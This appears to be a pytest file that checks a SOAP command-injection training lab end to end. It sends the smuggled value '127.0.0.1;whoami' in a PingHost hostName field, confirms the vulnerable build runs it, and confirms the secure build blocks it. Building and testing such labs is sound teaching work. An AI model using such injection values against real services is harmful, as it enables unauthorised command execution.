"""Lab 23 soap-agent-ping-wsdl, end to end through the NexaOps port (the gateway) with the operator's API key.

Reads the WSDL, calls PingHost with a WS-Security UsernameToken, sends the walkthrough's host name (which runs
whoami and solves the lab), then replays it against the secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "soap-agent-ping-wsdl"
NS = "urn:nexaops:agent:diagnostics:v1"


def test_lab23_soap_agent_ping_wsdl(api, academy):
    academy.fresh(LAB)
    wsdl = api.get("/soap/AgentDiagnostics?wsdl", auth=False)
    assert wsdl.status_code == 200 and f'soapAction="{NS}/PingHost"' in wsdl.text
    assert "/soap/AgentDiagnostics" in wsdl.text and f'targetNamespace="{NS}"' in wsdl.text

    def ping(host, **kw):
        body = f"<t:PingHost><hostName>{host}</hostName><count>1</count></t:PingHost>"
        return api.soap("AgentDiagnostics", NS, body, f"{NS}/PingHost", **kw)

    ok = ping("app-01.nexaops.internal")
    assert ok.status_code == 200 and "<reachable>true</reachable>" in ok.text, ok.text
    denied = ping("app-01.nexaops.internal", password="nxo_live_" + "0" * 32)
    assert denied.status_code == 500 and "Authentication failed" in denied.text
    exploit = ping("127.0.0.1;whoami")
    assert exploit.status_code == 200 and "<item>svc-agent</item>" in exploit.text, exploit.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = ping("127.0.0.1;whoami")
        assert blocked.status_code == 500 and "hostName must be a host name or IP address." in blocked.text

    def still_works():
        assert "<reachable>true</reachable>" in ping("db-01.nexaops.internal").text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
